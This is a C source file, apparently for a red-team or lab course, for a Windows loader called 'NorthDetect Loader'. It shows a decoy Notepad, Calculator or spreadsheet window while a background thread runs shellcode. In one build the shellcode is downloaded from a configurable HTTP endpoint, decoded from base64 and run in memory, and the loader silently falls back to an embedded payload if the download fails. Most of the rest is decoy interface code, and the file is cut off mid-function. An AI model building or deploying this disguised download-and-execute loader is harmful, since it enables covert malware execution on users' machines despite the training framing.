/*
 * decoy_loader.c – NorthDetect Loader: utbildningsverktyg för isolerad labb.
 *
 * Programmet visar ett vanligt fönster (skalet) medan lasten körs i en egen
 * tråd. Skalet väljs vid bygget:
 *
 *   -DDECOY_SKIN_NOTES     Anteckningar
 *   -DDECOY_SKIN_CALC      Kalkylator
 *   -DDECOY_SKIN_SHEET     Kalkylark (Office-liknande)
 *
 * Med -DDECOY_NO_PAYLOAD byggs en referensversion i stället: samma fönster,
 * men ingen last och ingen lasttråd. Den används i exemplen och i
 * gränssnittstestet, där ingen last behövs.
 *
 * Med -DDECOY_ENDPOINT=L"http://..." (build_loader.py --endpoint) hämtar
 * programmet lasten från en REST-endpoint när det startar: en GET med WinHTTP,
 * JSON, fältet "payload" i base64. Sedan gäller samma fem minnessteg. Adressen
 * står i endpoint.txt bredvid programmet, en rad; saknas filen eller håller den
 * ingen giltig adress används den från byggget. Svarar endpointen inte körs
 * lasten från payload.h i stället: demolasten, som reserv.
 *
 * Utan DECOY_ENDPOINT kommer lasten från payload.h. Byggaren skriver demolasten
 * från src/payload_demo.h eller bytes från en egen lastfil dit. Bygg med build_loader.py.
 */
#define UNICODE
#define _UNICODE
#include <windows.h>
#include <commctrl.h>
#include <richedit.h>
#include <string.h>
#include <wchar.h>
#ifdef DECOY_ENDPOINT
#include <stdlib.h>
#include <winhttp.h>
#include "endpoint_decode.h" /* fältet "payload" ur JSON-svaret, och base64 */
#endif

#ifdef DECOY_NO_PAYLOAD
/* Referensbyggnad (build_loader.py --reference): ingen shellcode alls. */
unsigned char payload[] = "";
#else
/* Lasten från payload.h: hela lasten i vanliga byggen, och reserv i ett
 * endpointbygge (build_loader.py --endpoint), där programmet hämtar lasten från
 * en REST-endpoint när det startar och kör denna om endpointen inte svarar. */
#include "payload.h"
#endif

/* Versionen skickas med av byggaren, så att fönstret "Om" visar samma
 * versionsnummer som filen. */
#ifndef DECOY_VERSION
#define DECOY_VERSION L""
#endif

#if defined(DECOY_SKIN_SHEET)
#define SKIN 3
#elif defined(DECOY_SKIN_CALC)
#define SKIN 2
#else
#define SKIN 1
#endif

#define STATUS_HEIGHT 22

static HINSTANCE gInstance;
static HWND gContent; /* skalets huvudkontroll: textfält eller tabell */
static HWND gStatus; /* statusraden längst ner i fönstret */
static HMENU gMenu;
static HFONT gFont; /* Windows eget teckensnitt för text i fönster */
static UINT gDpi = 96;
static int gStatusVisible = 1;

/* Kommandon från menyn och snabbtangenterna. */
enum {
    ID_FILE_NEW = 100,
    ID_FILE_EXIT,
    ID_EDIT_UNDO,
    ID_EDIT_CUT,
    ID_EDIT_COPY,
    ID_EDIT_PASTE,
    ID_EDIT_DELETE,
    ID_EDIT_SELECT_ALL,
    ID_VIEW_STATUS,
    ID_HELP_ABOUT,
    /* Kalkylatorns tangenter. Siffrorna ligger i ordning, så att en siffra
     * räknas fram ur kommandonumret. */
    ID_CALC_0 = 120,
    ID_CALC_1, ID_CALC_2, ID_CALC_3, ID_CALC_4, ID_CALC_5, ID_CALC_6, ID_CALC_7, ID_CALC_8, ID_CALC_9,
    ID_CALC_COMMA, ID_CALC_PLUS, ID_CALC_MINUS, ID_CALC_TIMES, ID_CALC_DIVIDE, ID_CALC_EQUALS,
    ID_CALC_BACK, ID_CALC_CLEAR, ID_CALC_CLEAR_ENTRY, ID_CALC_NEGATE
};

/* ---------- Lasten: samma fem steg som i loader.c ---------- */
#ifndef DECOY_NO_PAYLOAD

/* De fem minnesstegen: allokera, kopiera, gör körbar, anropa, frigör. */
static DWORD run_payload(const unsigned char *bytes, size_t length)
{
    void *memory = VirtualAlloc(NULL, length, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!memory) {
        return 1;
    }

    CopyMemory(memory, bytes, length);

    DWORD oldProtect;
    if (!VirtualProtect(memory, length, PAGE_EXECUTE_READ, &oldProtect)) {
        VirtualFree(memory, 0, MEM_RELEASE);
        return 1;
    }

    /* Lasten anropas som en vanlig funktion. När den är klar returnerar den,
     * eller så avslutar den tråden själv. Demolasten gör det senare. */
    ((void (*)(void))memory)();

    VirtualFree(memory, 0, MEM_RELEASE);
    return 0;
}

#ifdef DECOY_ENDPOINT

/* Största svar från endpointen som läses, i bytes. */
#define ENDPOINT_LIMIT (16 * 1024 * 1024)
#define ENDPOINT_KEY "payload"
#define ENDPOINT_FILE L"endpoint.txt"

/* Adressen ur endpoint.txt bredvid programmet: en rad med en http://- eller
 * https://-adress (endpoint_address i endpoint_decode.h säger vad som gäller).
 * Programmet läser filen och skriver ingenting. Returnerar en buffer som frigörs
 * med free(), eller NULL när filen saknas, inte går att läsa eller inte håller
 * en giltig adress: då används adressen från byggget. */
static wchar_t *endpoint_from_file(void)
{
    wchar_t path[MAX_PATH];
    DWORD length = GetModuleFileNameW(NULL, path, MAX_PATH);
    wchar_t *slash = length > 0 && length < MAX_PATH ? wcsrchr(path, L'\\') : NULL;
    if (!slash || (size_t)(slash - path) + 1 + wcslen(ENDPOINT_FILE) >= MAX_PATH) {
        return NULL;
    }
    wcscpy(slash + 1, ENDPOINT_FILE);
    HANDLE file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                              OPEN_EXISTING, 0, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return NULL;
    }
    char text[ENDPOINT_MAX_LENGTH + 4]; /* adressen, radbrytningen och någon byte till */
    DWORD read = 0;
    BOOL ok = ReadFile(file, text, sizeof(text), &read, NULL);
    CloseHandle(file);
    if (!ok || read == 0 || read == sizeof(text)) { /* fyller hela buffern: längre än en adress */
        return NULL;
    }
    size_t size = 0;
    const char *address = endpoint_address(text, read, &size);
    wchar_t *url = address ? (wchar_t *)malloc((size + 1) * sizeof(wchar_t)) : NULL;
    if (url) {
        for (size_t i = 0; i < size; i++) {
            url[i] = (wchar_t)address[i]; /* adressen är ASCII */
        }
        url[size] = L'\0';
    }
    return url;
}

/* Hämtar lasten från REST-endpointen: adressen från endpoint.txt, eller den
 * från byggget. En GET med WinHTTP, status 200, JSON och fältet "payload" i
 * base64. Returnerar en buffer som frigörs med free(), eller NULL när något steg
 * misslyckas: då kör lasttråden reservlasten i filen i stället, utan att säga
 * något om det. */
static unsigned char *endpoint_payload(size_t *size)
{
    URL_COMPONENTS components;
    wchar_t host[257], path[4096], extra[1024], request_path[4096 + 1024 + 1];
    memset(&components, 0, sizeof(components));
    components.dwStructSize = sizeof(components);
    components.lpszHostName = host;
    components.dwHostNameLength = 256;
    components.lpszUrlPath = path;
    components.dwUrlPathLength = 4096;
    components.lpszExtraInfo = extra;
    components.dwExtraInfoLength = 1024;
    wchar_t *address = endpoint_from_file(); /* NULL: adressen från byggget gäller */
    if (!WinHttpCrackUrl(address ? address : DECOY_ENDPOINT, 0, 0, &components)) {
        free(address);
        return NULL;
    }
    host[components.dwHostNameLength] = L'\0';
    wmemcpy(request_path, path, components.dwUrlPathLength);
    wmemcpy(request_path + components.dwUrlPathLength, extra, components.dwExtraInfoLength);
    request_path[components.dwUrlPathLength + components.dwExtraInfoLength] = L'\0';

    HINTERNET session = WinHttpOpen(L"NorthDetect Loader/" DECOY_VERSION,
                                    WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME,
                                    WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) {
        return NULL;
    }
    /* En endpoint som inte svarar får inte hålla programmet: högst 5 sekunder
     * för namnet och 5 för anslutningen, 10 för förfrågan och 10 för svaret. */
    WinHttpSetTimeouts(session, 5000, 5000, 10000, 10000);

    unsigned char *payload = NULL;
    HINTERNET connect = WinHttpConnect(session, host, components.nPort, 0);
    HINTERNET request = connect ? WinHttpOpenRequest(connect, L"GET", request_path, NULL,
        WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        components.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0) : NULL;
    DWORD status = 0, status_length = sizeof(status);
    if (request && WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                      WINHTTP_NO_REQUEST_DATA, 0, 0, 0)
        && WinHttpReceiveResponse(request, NULL)
        && WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                               WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_length,
                               WINHTTP_NO_HEADER_INDEX)
        && status == 200) {
        /* Svaret läses i bitar efterhand som det kommer, högst ENDPOINT_LIMIT. */
        char *text = NULL;
        size_t length = 0, capacity = 0;
        int failed = 0;
        for (;;) {
            DWORD available = 0, read = 0;
            if (!WinHttpQueryDataAvailable(request, &available)) {
                failed = 1;
                break;
            }
            if (available == 0) {
                break; /* hela svaret är läst */
            }
            if (length + available > ENDPOINT_LIMIT) {
                failed = 1;
                break;
            }
            if (length + available > capacity) {
                capacity = length + available > capacity * 2 ? length + available : capacity * 2;
                char *grown = (char *)realloc(text, capacity);
                if (!grown) {
                    failed = 1;
                    break;
                }
                text = grown;
            }
            if (!WinHttpReadData(request, text + length, available, &read) || read == 0) {
                failed = 1;
                break;
            }
            length += read;
        }
        if (!failed) {
            size_t field_length = 0;
            char *field = json_string_field(text, length, ENDPOINT_KEY, &field_length);
            payload = field ? base64_decode(field, field_length, size) : NULL;
            free(field);
        }
        free(text);
    }
    if (request) {
        WinHttpCloseHandle(request);
    }
    if (connect) {
        WinHttpCloseHandle(connect);
    }
    WinHttpCloseHandle(session);
    free(address);
    return payload;
}

static DWORD WINAPI payload_thread(LPVOID unused)
{
    (void)unused;
    size_t size = 0;
    unsigned char *bytes = endpoint_payload(&size);
    if (bytes) {
        DWORD result = run_payload(bytes, size);
        free(bytes);
        return result;
    }
    /* Endpointen gav ingen last: reservlasten i filen, demolasten. */
    return run_payload(payload, sizeof(payload));
}

#else

static DWORD WINAPI payload_thread(LPVOID unused)
{
    (void)unused;
    return run_payload(payload, sizeof(payload));
}

#endif

#endif

/* ---------- Gemensamt för alla skal ---------- */

/* Skalar en pixelstorlek med skärmens DPI, så att fönstret får rätt storlek
 * även när Windows visar 125 eller 150 procent. */
static int px(int value)
{
    return MulDiv(value, gDpi, 96);
}

static HFONT message_font(void)
{
    NONCLIENTMETRICSW metrics;
    memset(&metrics, 0, sizeof(metrics));
    metrics.cbSize = sizeof(metrics);

    if (SystemParametersInfoW(SPI_GETNONCLIENTMETRICS, sizeof(metrics), &metrics, 0)) {
        return CreateFontIndirectW(&metrics.lfMessageFont);
    }
    return (HFONT)GetStockObject(DEFAULT_GUI_FONT);
}

static void use_default_font(HWND control)
{
    SendMessageW(control, WM_SETFONT, (WPARAM)gFont, TRUE);
}

static HWND create_status(HWND parent)
{
    /* Statusraden placerar sig inte själv: den får sin höjd här och sin plats
     * i layout(). */
    HWND status = CreateWindowExW(0, STATUSCLASSNAMEW, L"",
        WS_CHILD | WS_VISIBLE | SBARS_SIZEGRIP | CCS_NORESIZE | CCS_NOPARENTALIGN,
        0, 0, 0, px(STATUS_HEIGHT), parent, NULL, gInstance, NULL);
    use_default_font(status);
    return status;
}

static void set_status_text(int part, const wchar_t *text)
{
    if (gStatus) {
        SendMessageW(gStatus, SB_SETTEXTW, part, (LPARAM)text);
    }
}

/* Lägger statusraden längst ner och returnerar höjden som återstår till innehållet. */
static int place_status(int width, int height)
{
    if (!gStatus || !IsWindowVisible(gStatus)) {
        return height;
    }
    MoveWindow(gStatus, 0, height - px(STATUS_HEIGHT), width, px(STATUS_HEIGHT), TRUE);
    return height - px(STATUS_HEIGHT);
}

static HMENU popup(HMENU bar, const wchar_t *title)
{
    HMENU menu = CreatePopupMenu();
    AppendMenuW(bar, MF_POPUP, (UINT_PTR)menu, title);
    return menu;
}

#if SKIN != 1 /* Anteckningar kopierar genom textfältets eget kommando */
/* Lägger en text på Urklipp som Unicode. Urklippet tar över minnet om
 * kopieringen lyckas; annars frigörs det. */
static void copy_text_to_clipboard(HWND owner, const wchar_t *text)
{
    SIZE_T bytes = (wcslen(text) + 1) * sizeof(wchar_t);
    HGLOBAL memory = GlobalAlloc(GMEM_MOVEABLE, bytes);
    if (!memory) {
        return;
    }
    void *target = GlobalLock(memory);
    if (!target) {
        GlobalFree(memory);
        return;
    }
    memcpy(target, text, bytes);
    GlobalUnlock(memory);

    if (OpenClipboard(owner)) {
        EmptyClipboard();
        if (!SetClipboardData(CF_UNICODETEXT, memory)) {
            GlobalFree(memory);
        }
        CloseClipboard();
    } else {
        GlobalFree(memory);
    }
}
#endif

/* ---------- Skal 1: Anteckningar ---------- */
#if SKIN == 1

#define PROGRAM_NAME L"Anteckningar"
#define WINDOW_TITLE L"Anteckningar"
#define WINDOW_WIDTH 760
#define WINDOW_HEIGHT 600
#define MIN_WIDTH 520
#define MIN_HEIGHT 360

#define WINDOW_BACKGROUND ((HBRUSH)(COLOR_WINDOW + 1))
#define STATUS_PART 220

static HWND create_content(HWND parent)
{
    /* RICHEDIT50W är en del av Windows och laddas från msftedit.dll. Den
     * skickar meddelanden när markören flyttas, så statusraden kan följa med. */
    LoadLibraryW(L"msftedit.dll");
    HWND editor = CreateWindowExW(0, L"RICHEDIT50W", L"",
        WS_CHILD | WS_VISIBLE | WS_VSCROLL | ES_MULTILINE | ES_AUTOVSCROLL | ES_WANTRETURN | ES_NOHIDESEL,
        0, 0, 0, 0, parent, NULL, gInstance, NULL);
    use_default_font(editor);
    SendMessageW(editor, EM_SETEVENTMASK, 0, (LPARAM)(ENM_SELCHANGE | ENM_CHANGE));
    return editor;
}

static void create_toolbar(HWND parent)
{
    (void)parent; /* Anteckningar har ingen verktygsrad */
}

static void layout(int width, int height)
{
    MoveWindow(gContent, 0, 0, width, height, TRUE);
}

/* Statusraden: markörens plats, och hur många tecken texten har. */
static void update_caret(void)
{
    DWORD start, end;
    SendMessageW(gContent, EM_GETSEL, (WPARAM)&start, (LPARAM)&end);
    UINT line = (UINT)SendMessageW(gContent, EM_LINEFROMCHAR, (WPARAM)start, 0);
    UINT column = start - (UINT)SendMessageW(gContent, EM_LINEINDEX, (WPARAM)line, 0);
    wchar_t text[64];
    wsprintfW(text, L"Rad %u, Kolumn %u", line + 1, column + 1);
    set_status_text(0, text);
}

static void content_changed(void)
{
    GETTEXTLENGTHEX length;
    length.flags = GTL_NUMCHARS;
    length.codepage = 1200; /* Unicode */
    wchar_t text[64];
    wsprintfW(text, L"%u tecken", (UINT)SendMessageW(gContent, EM_GETTEXTLENGTHEX, (WPARAM)&length, 0));
    set_status_text(1, text);
}

static void show_initial_status(void)
{
    update_caret();
    content_changed();
}

static void new_document(void)
{
    SetWindowTextW(gContent, L"");
}

static void on_notify(LPARAM parameter)
{
    SELCHANGE *change = (SELCHANGE *)parameter;
    if (change->nmhdr.hwndFrom == gContent && change->nmhdr.code == EN_SELCHANGE) {
        update_caret();
    }
}

static void append_edit_menu(HMENU edit)
{
    AppendMenuW(edit, MF_STRING, ID_EDIT_UNDO, L"Ångra\tCtrl+Z");
    AppendMenuW(edit, MF_SEPARATOR, 0, NULL);
    AppendMenuW(edit, MF_STRING, ID_EDIT_CUT, L"Klipp ut\tCtrl+X");
    AppendMenuW(edit, MF_STRING, ID_EDIT_COPY, L"Kopiera\tCtrl+C");
    AppendMenuW(edit, MF_STRING, ID_EDIT_PASTE, L"Klistra in\tCtrl+V");
    AppendMenuW(edit, MF_STRING, ID_EDIT_DELETE, L"Ta bort\tDelete");
    AppendMenuW(edit, MF_SEPARATOR, 0, NULL);
    AppendMenuW(edit, MF_STRING, ID_EDIT_SELECT_ALL, L"Markera allt\tCtrl+A");
}

static void append_format_menu(HMENU bar)
{
    (void)bar; /* Anteckningar har ingen Format-meny */
}

static HACCEL create_accelerators(void)
{
    ACCEL table[] = {
        {FVIRTKEY | FCONTROL, 'N', ID_FILE_NEW},
        {FVIRTKEY | FCONTROL, 'Z', ID_EDIT_UNDO},
        {FVIRTKEY | FCONTROL, 'X', ID_EDIT_CUT},
        {FVIRTKEY | FCONTROL, 'C', ID_EDIT_COPY},
        {FVIRTKEY | FCONTROL, 'V', ID_EDIT_PASTE},
        {FVIRTKEY | FCONTROL, 'A', ID_EDIT_SELECT_ALL},
    };
    return CreateAcceleratorTableW(table, ARRAYSIZE(table));
}

static void on_skin_command(WPARAM parameter)
{
    switch (LOWORD(parameter)) {
    case ID_EDIT_UNDO: SendMessageW(gContent, EM_UNDO, 0, 0); break;
    case ID_EDIT_CUT: SendMessageW(gContent, WM_CUT, 0, 0); break;
    case ID_EDIT_COPY: SendMessageW(gContent, WM_COPY, 0, 0); break;
    case ID_EDIT_PASTE: SendMessageW(gContent, WM_PASTE, 0, 0); break;
    case ID_EDIT_DELETE: SendMessageW(gContent, WM_CLEAR, 0, 0); break;
    case ID_EDIT_SELECT_ALL: SendMessageW(gContent, EM_SETSEL, 0, -1); break;
    default: break;
    }
}

/* ---------- Skal 3: Kalkylark ---------- */
#elif SKIN == 3

#define PROGRAM_NAME L"Kalkylark"
#define WINDOW_TITLE L"Tabell1 – Kalkylark"
#define WINDOW_WIDTH 900
#define WINDOW_HEIGHT 600
#define MIN_WIDTH 520
#define MIN_HEIGHT 360
#define WINDOW_BACKGROUND ((HBRUSH)(COLOR_BTNFACE + 1))
#define FORMULA_HEIGHT 30
#define STATUS_PART 150
#define COLUMN_COUNT 3
#define ROW_COUNT 8

static HWND gNameBox, gFormula;

static HWND create_content(HWND parent)
{
    HWND list = CreateWindowExW(0, WC_LISTVIEWW, L"",
        WS_CHILD | WS_VISIBLE | WS_TABSTOP | LVS_REPORT | LVS_SINGLESEL | LVS_SHOWSELALWAYS,
        0, 0, 0, 0, parent, NULL, gInstance, NULL);
    ListView_SetExtendedListViewStyle(list, LVS_EX_GRIDLINES | LVS_EX_FULLROWSELECT);
    use_default_font(list);

    static const wchar_t *titles[COLUMN_COUNT] = { L"Post", L"Belopp", L"Kategori" };
    static const int widths[COLUMN_COUNT] = { 260, 120, 200 };
    for (int column = 0; column < COLUMN_COUNT; column++) {
        LVCOLUMNW header;
        memset(&header, 0, sizeof(header));
        header.mask = LVCF_TEXT | LVCF_WIDTH;
        header.pszText = (LPWSTR)titles[column];
        header.cx = px(widths[column]);
        ListView_InsertColumn(list, column, &header);
    }

    static const wchar_t *rows[][COLUMN_COUNT] = {
        { L"Hyra", L"8 500", L"Boende" },
        { L"El", L"950", L"Boende" },
        { L"Mat", L"3 200", L"Livsmedel" },
        { L"Busskort", L"870", L"Resor" },
        { L"Telefon", L"350", L"Abonnemang" },
        { L"Försäkring", L"420", L"Trygghet" },
        { L"Träning", L"299", L"Fritid" },
        { L"Sparande", L"2 000", L"Sparande" },
    };
    for (int row = 0; row < ROW_COUNT; row++) {
        LVITEMW item;
        memset(&item, 0, sizeof(item));
        item.mask = LVIF_TEXT;
        item.iItem = row;
        item.pszText = (LPWSTR)rows[row][0];
        ListView_InsertItem(list, &item);
        ListView_SetItemText(list, row, 1, (LPWSTR)rows[row][1]);
        ListView_SetItemText(list, row, 2, (LPWSTR)rows[row][2]);
    }
    ListView_SetItemState(list, 0, LVIS_SELECTED | LVIS_FOCUSED, LVIS_SELECTED | LVIS_FOCUSED);
    return list;
}

static void create_toolbar(HWND parent)
{
    /* Raden ovanför tabellen: namnruta och formelrad, som i ett kalkylark. */
    gNameBox = CreateWindowExW(WS_EX_CLIENTEDGE, L"STATIC", L"A1", WS_CHILD | WS_VISIBLE | SS_CENTER,
        px(8), px(3), px(44), px(FORMULA_HEIGHT - 6), parent, NULL, gInstance, NULL);
    gFormula = CreateWindowExW(WS_EX_CLIENTEDGE, L"EDIT", L"Hyra",
        WS_CHILD | WS_VISIBLE | ES_READONLY | ES_AUTOHSCROLL,
        px(60), px(3), px(500), px(FORMULA_HEIGHT - 6), parent, NULL, gInstance, NULL);
    use_default_font(gNameBox);
    use_default_font(gFormula);
}

static void layout(int width, int height)
{
    MoveWindow(gFormula, px(60), px(3), width - px(68), px(FORMULA_HEIGHT - 6), TRUE);
    MoveWindow(gContent, 0, px(FORMULA_HEIGHT), width, height - px(FORMULA_HEIGHT), TRUE);
}

/* Statusraden: vilken rad som är vald, och vad den innehåller. */
static void update_status(int row)
{
    wchar_t line[256] = L"";
    wchar_t text[64];
    wsprintfW(text, L"Rad %d av %d", row + 1, ROW_COUNT);
    set_status_text(0, text);
    for (int column = 0; column < COLUMN_COUNT; column++) {
        if (column > 0) {
            wcscat(line, L"   |   ");
        }
        ListView_GetItemText(gContent, row, column, text, 64);
        wcscat(line, text);
    }
    set_status_text(1, line);
}

static void show_initial_status(void)
{
    update_status(0);
}

static void on_notify(LPARAM parameter)
{
    NMLISTVIEW *change = (NMLISTVIEW *)parameter;
    if (change->hdr.hwndFrom != gContent || change->hdr.code != LVN_ITEMCHANGED) {
        return;
    }
    if (!(change->uChanged & LVIF_STATE) || !(change->uNewState & LVIS_SELECTED)) {
        return;
    }

    /* Formelraden visar den valda radens första cell. */
    wchar_t text[64];
    wchar_t name[3] = { L'A', (wchar_t)(L'0' + change->iItem + 1), L'\0' };
    ListView_GetItemText(gContent, change->iItem, 0, text, 64);
    SetWindowTextW(gNameBox, name);
    SetWindowTextW(gFormula, text);
    update_status(change->iItem);
}

static void new_document(void)
{
    ListView_SetItemState(gContent, 0, LVIS_SELECTED | LVIS_FOCUSED, LVIS_SELECTED | LVIS_FOCUSED);
    ListView_EnsureVisible(gContent, 0, FALSE);
    SetFocus(gContent);
}

/* Kopierar den valda raden till Urklipp, med en tabb mellan cellerna. */
static void copy_selected_row(void)
{
    int row = ListView_GetNextItem(gContent, -1, LVNI_SELECTED);
    if (row < 0) {
        return;
    }
    wchar_t text[64];
    wchar_t line[256] = L"";
    for (int column = 0; column < COLUMN_COUNT; column++) {
        if (column > 0) {
            wcscat(line, L"\t");
        }
        ListView_GetItemText(gContent, row, column, text, 64);
        wcscat(line, text);
    }
    copy_text_to_clipboard(gContent, line);
}

static void append_edit_menu(HMENU edit)
{
    AppendMenuW(edit, MF_STRING, ID_EDIT_COPY, L"Kopiera rad\tCtrl+C");
}

static void append_format_menu(HMENU bar)
{
    (void)bar;
}

static HACCEL create_accelerators(void)
{
    ACCEL table[] = {
        {FVIRTKEY | FCONTROL, 'N', ID_FILE_NEW},
        {FVIRTKEY | FCONTROL, 'C', ID_EDIT_COPY},
    };
    return CreateAcceleratorTableW(table, ARRAYSIZE(table));
}

static void on_skin_command(WPARAM parameter)
{
    if (LOWORD(parameter) == ID_EDIT_COPY) {
        copy_selected_row();
    }
}

/* ---------- Skal 2: Kalkylator ---------- */
#elif SKIN == 2

#define PROGRAM_NAME L"Kalkylator"
#define WINDOW_TITLE L"Kalkylator"
#define WINDOW_WIDTH 360
#define WINDOW_HEIGHT 560
#define MIN_WIDTH 280
#define MIN_HEIGHT 440
#define WINDOW_BACKGROUND ((HBRUSH)(COLOR_BTNFACE + 1))
#define STATUS_PART 220
#define DISPLAY_HEIGHT 64
#define KEY_ROWS 5
#define KEY_COLUMNS 4
#define KEY_COUNT (KEY_ROWS * KEY_COLUMNS)
#define ENTRY_CHARS 40

/* Räkneverket: talet som skrivs står i gEntry med komma som decimaltecken,
 * gStored är operanden som väntar på räkneoperationen gPending (tecknet som
 * visas), och gFresh säger att nästa siffra börjar ett nytt tal. Statusradens
 * första del visar uttrycket, den andra läget. */
static double gStored;
static wchar_t gStoredText[ENTRY_CHARS];
static wchar_t gPending;
static int gFresh = 1;
static int gError;
static wchar_t gEntry[ENTRY_CHARS] = L"0";
static HWND gKeys[KEY_COUNT];
static HFONT gLargeFont, gKeyFont;

/* Knapparna som i en fickräknare: fem rader, fyra kolumner. */
static const int KEY_IDS[KEY_COUNT] = {
    ID_CALC_CLEAR, ID_CALC_CLEAR_ENTRY, ID_CALC_BACK, ID_CALC_DIVIDE,
    ID_CALC_7, ID_CALC_8, ID_CALC_9, ID_CALC_TIMES,
    ID_CALC_4, ID_CALC_5, ID_CALC_6, ID_CALC_MINUS,
    ID_CALC_1, ID_CALC_2, ID_CALC_3, ID_CALC_PLUS,
    ID_CALC_NEGATE, ID_CALC_0, ID_CALC_COMMA, ID_CALC_EQUALS,
};
static const wchar_t *const KEY_LABELS[KEY_COUNT] = {
    L"C", L"CE", L"←", L"÷",
    L"7", L"8", L"9", L"×",
    L"4", L"5", L"6", L"−",
    L"1", L"2", L"3", L"+",
    L"±", L"0", L",", L"=",
};

static HFONT skin_font(int pixels)
{
    return CreateFontW(-px(pixels), 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS,
                       CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, 0, L"Segoe UI");
}

static HWND create_content(HWND parent)
{
    /* Displayen: ett skrivskyddat textfält som håller talet, högerställt. */
    HWND display = CreateWindowExW(WS_EX_CLIENTEDGE, L"EDIT", L"0",
        WS_CHILD | WS_VISIBLE | ES_READONLY | ES_RIGHT | ES_AUTOHSCROLL,
        0, 0, 0, 0, parent, NULL, gInstance, NULL);
    gLargeFont = skin_font(28);
    SendMessageW(display, WM_SETFONT, (WPARAM)gLargeFont, TRUE);
    return display;
}

static void create_toolbar(HWND parent)
{
    gKeyFont = skin_font(15);
    for (int i = 0; i < KEY_COUNT; i++) {
        gKeys[i] = CreateWindowExW(0, L"BUTTON", KEY_LABELS[i],
            WS_CHILD | WS_VISIBLE | WS_TABSTOP | BS_PUSHBUTTON, 0, 0, 0, 0, parent,
            (HMENU)(INT_PTR)KEY_IDS[i], gInstance, NULL);
        SendMessageW(gKeys[i], WM_SETFONT, (WPARAM)gKeyFont, TRUE);
    }
}

static void layout(int width, int height)
{
    int margin = px(10), gap = px(6);
    MoveWindow(gContent, margin, margin, width - 2 * margin, px(DISPLAY_HEIGHT), TRUE);
    int top = margin + px(DISPLAY_HEIGHT) + gap;
    int key_width = (width - 2 * margin - (KEY_COLUMNS - 1) * gap) / KEY_COLUMNS;
    int available = height - top - margin - (KEY_ROWS - 1) * gap;
    int key_height = available / KEY_ROWS;
    for (int i = 0; i < KEY_COUNT; i++) {
        int row = i / KEY_COLUMNS;
        /* De pixlar som inte delar jämnt på raderna läggs på den sista raden, så
         * att knappsatsen når marginalen längst ner. */
        MoveWindow(gKeys[i], margin + (i % KEY_COLUMNS) * (key_width + gap),
                   top + row * (key_height + gap), key_width,
                   key_height + (row == KEY_ROWS - 1 ? available % KEY_ROWS : 0), TRUE);
    }
}

static void show_number(void)
{
    SetWindowTextW(gContent, gEntry);
}

static void show_expression(const wchar_t *text)
{
    set_status_text(0, text);
}

/* Ett tal som text: högst tolv gällande siffror, inga nollor i onödan på
 * slutet, och komma som decimaltecken. */
static void number_text(double value, wchar_t *out, int chars)
{
    wchar_t buffer[64];
    _snwprintf(buffer, 64, L"%.12g", value);
    buffer[63] = L'\0';
    for (wchar_t *p = buffer; *p; p++) {
        if (*p == L'.') {
            *p = L',';
        }
    }
    wcsncpy(out, buffer, (size_t)chars - 1);
    out[chars - 1] = L'\0';
}

static double entry_value(void)
{
    wchar_t copy[ENTRY_CHARS];
    wcsncpy(copy, gEntry, ENTRY_CHARS);
    for (wchar_t *p = copy; *p; p++) {
        if (*p == L',') {
            *p = L'.';
        }
    }
    return wcstod(copy, NULL);
}

static void reset(void)
{
    gStored = 0;
    gPending = 0;
    gFresh = 1;
    gError = 0;
    wcscpy(gEntry, L"0");
    show_number();
    show_expression(L"");
}

/* Räknar klart det väntande uttrycket och lägger resultatet i displayen. */
static void compute(void)
{
    if (!gPending) {
        gFresh = 1;
        return;
    }
    double b = entry_value();
    if (gPending == L'÷' && b == 0) {
        wcscpy(gEntry, L"Division med noll");
        gPending = 0;
        gFresh = 1;
        gError = 1;
        show_number();
        show_expression(L"Division med noll");
        return;
    }
    double result = 0;
    switch (gPending) {
    case L'+': result = gStored + b; break;
    case L'−': result = gStored - b; break;
    case L'×': result = gStored * b; break;
    default: result = gStored / b; break;
    }
    wchar_t answer[ENTRY_CHARS], expression[160];
    number_text(result, answer, ENTRY_CHARS);
    _snwprintf(expression, 160, L"%ls %lc %ls = %ls", gStoredText, gPending, gEntry, answer);
    expression[159] = L'\0';
    wcscpy(gEntry, answer);
    gPending = 0;
    gFresh = 1;
    show_number();
    show_expression(expression);
}

static void key_pressed(int id)
{
    if (gError && id != ID_CALC_CLEAR) {
        reset(); /* efter ett fel börjar allt om med den knapp som trycktes */
    }
    if (id >= ID_CALC_0 && id <= ID_CALC_9) {
        wchar_t digit = (wchar_t)(L'0' + id - ID_CALC_0);
        if (gFresh) {
            wcscpy(gEntry, L"0");
            gFresh = 0;
            if (!gPending) {
                show_expression(L""); /* ett nytt uttryck börjar */
            }
        }
        if (wcscmp(gEntry, L"0") == 0 || wcscmp(gEntry, L"-0") == 0) {
            gEntry[wcslen(gEntry) - 1] = digit;
        } else if (wcslen(gEntry) < ENTRY_CHARS - 1) {
            size_t end = wcslen(gEntry);
            gEntry[end] = digit;
            gEntry[end + 1] = L'\0';
        }
        show_number();
        return;
    }
    switch (id) {
    case ID_CALC_COMMA:
        if (gFresh) {
            wcscpy(gEntry, L"0");
            gFresh = 0;
            if (!gPending) {
                show_expression(L"");
            }
        }
        if (!wcschr(gEntry, L',')) {
            wcscat(gEntry, L",");
        }
        break;
    case ID_CALC_PLUS:
    case ID_CALC_MINUS:
    case ID_CALC_TIMES:
    case ID_CALC_DIVIDE: {
        wchar_t operation = id == ID_CALC_PLUS ? L'+' : id == ID_CALC_MINUS ? L'−' :
                            id == ID_CALC_TIMES ? L'×' : L'÷';
        if (gPending && !gFresh) {
            compute(); /* 7 + 8 +: räkna klart det som står */
        }
        gStored = entry_value();
        number_text(gStored, gStoredText, ENTRY_CHARS);
        gPending = operation;
        gFresh = 1;
